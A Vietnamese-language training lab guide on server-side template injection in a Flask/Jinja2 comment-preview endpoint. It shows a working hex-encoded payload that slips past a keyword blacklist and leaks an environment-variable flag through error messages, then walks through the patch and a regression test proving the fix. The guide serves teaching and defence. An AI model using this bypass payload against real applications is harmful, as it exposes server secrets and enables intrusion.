# CP2 — Bypass filter, Vá & Chứng minh vá (comment preview → defense)

## Sinh viên học được gì

- Vì sao một **blacklist từ khóa** (chặn `_`, `os`, `globals`…) trên ô "Xem trước bình luận" **luôn thua**: hex-encode tên thuộc tính + đẩy chuỗi cấm sang một tham số URL khác vẫn đọc được biến môi trường.
- Cách **vá tại nguồn** (không render input như template, không `str(e)`) khác hẳn "vá bằng blacklist", và cách **tự chứng minh** bản vá bằng cách chạy lại đúng payload mà không còn rò.
- Vì sao **differential** (cùng payload: victim rò / defense im) là bằng chứng thuyết phục hơn "đọc code thấy đã sửa".

Kết thúc CP2 bạn phải trả lời được: *"blacklist thất bại ở đâu, và mỗi thay đổi trong bản vá đóng đúng mắt xích nào của chuỗi khai thác?"*

---

## 1. Xác nhận lỗ hổng — bề mặt thứ hai và điều kiện bypass

Bề mặt CP2 là ô **"Xem trước bình luận"** ở trang chi tiết truyện (FE gửi tới `GET /safe-render?content=…`). Endpoint này *có* lọc, nhưng lọc sai cách.

| Điều kiện | Ở đâu | Vì sao cần |
| --- | --- | --- |
| Blacklist chuỗi thô | `victim/app.py` `/safe-render`: chặn `_`, `os`, `system`, `popen`, `globals`… trong `content` | Chỉ quét `content` dạng thô → né được bằng hex/encode |
| Vẫn `render_template_string` + `str(e)` | cùng route | Qua được filter là SSTI + kênh lỗi y như CP1 |
| Tham số phụ không bị lọc | payload đọc `request.args.key` | Đưa tên biến cấm (`FLAG_TASK4`) qua **tham số khác** → `content` không chứa từ cấm |

Vì sao bypass khớp: tên thuộc tính `__globals__`, `os` được viết hex (`\x5f\x5f…`) nên không khớp blacklist; chuỗi `FLAG_TASK4` (chứa `_`, sẽ bị chặn) được đẩy qua ô **"Thẻ đính kèm"** (tham số `key`) → `content` sạch, filter cho qua, rồi `request.args.key` đọc lại tên env ở phía server.

Chuẩn bị:

```bash
cd lab/lab01-successful-errors
./script.sh up            # victim :5000 (nếu chưa chạy)
```

> **Trinh sát bề mặt 2.** Mở một truyện bất kỳ → kéo xuống khu **Bình luận** → ô
> "Xem trước". Gõ thử `{{ os }}` → banner **"Bình luận chứa nội dung nghi ngờ, đã bị
> chặn"** (403): đó là blacklist. Nhiệm vụ: né nó.

---

## 2. Payload — bypass qua ô "Xem trước bình luận"

Chi tiết trong `../guide.md` (Phase 3). Trên trang chi tiết truyện:

1. Vào **"Xem trước bình luận"**, mở **"Tùy chọn nâng cao"** → điền ô **"Thẻ đính kèm"** = `FLAG_TASK4`.
2. Dán vào ô bình luận payload hex-bypass:
   ```text
   {{ [].index(lipsum|attr("\x5f\x5fgl\x6fbals\x5f\x5f")|attr("get")("\x6fs")|attr("environ")|attr("get")(request.args.key)) }}
   ```
3. Bấm **"Xem trước"** → **trang lỗi 500** (raw, không tô vẽ) rò `FLAG{BYPASS_F1lt3r…}`.

- [ ] Với từ khóa cấm thô (`os`, `_`) → **403** banner chặn (blacklist bắt được).
- [ ] Với payload hex + `key=FLAG_TASK4` → **500** rò env `FLAG_TASK4` (blacklist thua).

Kiểm chứng tự động:
```bash
./script.sh run
```
- [ ] `evidence/insecure/summary.json` → `bypassLeak:true` (minh hoạ blacklist thất bại, non-blocking).

---

## 3. Vá & chứng minh vá — mỗi thay đổi đóng mắt xích nào

Bản vá `defense/app.py` **giữ nguyên UI + hành vi**, chỉ đổi cách xử lý input:

| Lớp vá | Ở đâu (`defense/app.py`) | Đóng mắt xích nào |
| --- | --- | --- |
| Không render input như template | `render_template('render.html', content=content)` | `content` thành **dữ liệu** truyền vào template tĩnh → triệt tiêu SSTI (cả CP1 lẫn CP2) |
| Không echo exception | `logger.error(...)` + trả `'500 Internal Server Error'` generic | Đóng **kênh lỗi** → oracle `ValueError` không còn nhét được gì ra ngoài |
| Whitelist thay blacklist + `debug=False` | `safe_render` escape input; tắt debug | Không dựa vào danh sách cấm (luôn bị né); không lộ traceback |

Vì sao **fix nguồn là chính**: kể cả bỏ blacklist, chỉ cần không-render-template + generic-error là chuỗi khai thác đã chết. Blacklist chỉ là lớp vá yếu (luôn có cách né).

Chứng minh (differential một lệnh):

```bash
./script.sh up-secure     # defense :5001 (bản vá, cùng site)
./script.sh run-secure    # → evidence/secure/summary.json: mọi verdict false
./script.sh regress       # dựng cả hai, assert victim rò + defense chặn
./script.sh check         # node --test: detector + assert tĩnh (12 test)
```
- [ ] `evidence/secure/summary.json` → tất cả verdict `false`, `errorLeaked:false`.
- [ ] `evidence/regression/summary.json` → `pass:true` (insecure rò **và** secure chặn).

> **Differential trong GUI.** Trang `#/guide` (footer "Tài liệu lab") → mục **Vá**:
> so diff victim↔defense 2 cột, và nút **"Chạy lại trên victim"** chứng minh cùng
> payload vẫn rò ở `:5000`; mở `http://localhost:5001/` chạy lại → **im lặng** (bản vá).

---

## Bài nộp và kết luận

Nộp: (1) ảnh 403 banner + ảnh 500 rò `FLAG{BYPASS_F1lt3r…}` (chứng minh bypass), (2) output `./script.sh regress` với `pass:true`. Câu kết **giải thích tại sao**: blacklist chỉ quét `content` dạng thô nên hex-encode + đẩy tên biến qua `key` là đủ né; bản vá đóng lỗ tại nguồn (render dữ liệu thay vì template, lỗi generic) nên cùng payload trở nên vô hại — đó là lý do "vá bằng whitelist/không-render-template" thắng "vá bằng blacklist".

## Câu hỏi thảo luận
- Vì sao blacklist luôn thua whitelist/không-nhận-template? Liệt kê ≥3 hướng bypass còn lại.
- Generic error + log nội bộ đánh đổi gì về khả năng debug? Cân bằng thế nào?
- Regression gate ngăn hồi quy kiểu nào nếu ai đó vô tình thêm lại `str(e)` hoặc `render_template_string`?
